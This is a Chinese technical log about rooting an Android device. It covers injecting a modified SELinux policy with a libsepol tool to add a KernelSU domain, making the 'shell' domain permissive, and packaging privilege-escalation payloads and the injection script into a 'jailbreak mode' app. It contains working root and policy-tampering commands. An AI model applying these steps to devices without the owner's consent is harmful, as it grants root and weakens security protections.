- 验证：`adb shell '/system/bin/su -c "cat /proc/self/attr/current; getenforce"'` -> `u:r:ksu:s0` / `Enforcing`

### 为什么之前注入失败
`KSU-JAILBREAK.md` 已记录：本机 `security/selinux` 内部结构体布局与 vanilla 5.4.281 不一致，
模块的 `security_read_policy -> policydb_read` 读出 `policyvers=0` 后崩；设备 kheaders 里也没有
`security/selinux` 内部头，无法用 vanilla 头重建。所以之前用 `skiprules=1` 跳过。

### 这次的做法（不改模块、不重建）
用 **libsepol（用户态）** 直接改运行中的策略文件，再经 root 通道写回内核：

1. 读 `/sys/fs/selinux/policy`（1356342 字节，policyvers=30）
2. 用 libsepol 解析并追加：
   - 类型 `ksu`（属性 domain / mlstrustedsubject / netdomain / bluetoothdomain）
   - 类型 `ksu_file`（file_type / mlstrustedobject）
   - `ksu` 与 **`shell`** 都设为 permissive
   - 角色 r 关联 ksu
（`shell` 必须 permissive：KSU 的 sucompat 用 `ksu_cred`（shell 域）打开 ksud，Enforcing 下不放行）
3. `policydb_write` 生成新策略（1356505 字节）
4. 经 root 通道 `dd ... of=/sys/fs/selinux/load bs=<size> count=1` 单次写入（只接受整包一次写）
5. `echo 1 > /sys/fs/selinux/enforce`

### 文件
- `/sdcard/ghostlock-handoff/bin/add_ksu`：aarch64 **静态** 工具（读策略 -> 加 ksu 域 -> 写策略）
- `/sdcard/ghostlock-handoff/bin/add_ksu.c`：源码（libsepol，静态链接）
- `/sdcard/ghostlock-handoff/selinux_inject.sh`：一键脚本（root 执行，可重复跑）
- App「提权助手」的「越狱模式」已在加载模块后自动执行该脚本（第 3/4 步）

### 每次开机后的完整顺序
1. 重新提权（无线调试 / Shizuku / 电脑，看当时条件）
2. 加载 KSU 模块（`t41.sh`，仍是 skiprules=1）
3. 执行 `sh /sdcard/ghostlock-handoff/selinux_inject.sh`（App 越狱模式会自动做）
4. `su` 即得 `u:r:ksu:s0`，全局 Enforcing

### 注意
- 注入只存在于内核内存，重启即消失，每次开机要重做第 3 步
- `shell` 域被设为 permissive（root 通道、adb shell 及 KSU 内部凭证依赖它）；`ksu` 域也是 permissive（KernelSU 设计如此）
- 策略加载必须整包一次写入；分块写会 EINVAL（已验证）
- 写入错误数据会被内核拒绝（magic 校验），不会损坏系统；出问题重启即可
- 备份：原始策略在 `/data/local/tmp/policy_now.bin`（重启后失效，但可从 `/sys/fs/selinux/policy` 重新导出）
### 追加（20:11）：App v1.3 已集成
- App 现在自带 ksu_one.ko / t41.sh / ksuadmin / assu（assets），新机/重启后「越狱模式」= 释放模块 -> 加载 -> **自动执行 selinux_inject.sh** -> 重启管理器
- 本次验证用的就是 App v1.3（versionCode 4）+ 设备端脚本，su = u:r:ksu:s0、getenforce = Enforcing
### 追加（20:20）：App v1.4 完全自包含
APK assets 现在包含：
- assets/ksu/：ksu_one.ko、t41.sh、ksuadmin、assu（越狱模块）
- assets/bin/：gl281、rsh、root_payload.sh（提权 payload）
- assets/fix/：add_ksu（静态）、selinux_inject.sh（SELinux 注入）

「越狱模式」流程：释放 KSU -> stage 到 /data/local/tmp -> 加载模块 -> 释放 fix -> 执行注入 -> 重启管理器 -> su 验证。版本 v1.4 / versionCode 5，APK 在 /sdcard/Download/DSH-Go/roothelper.apk。
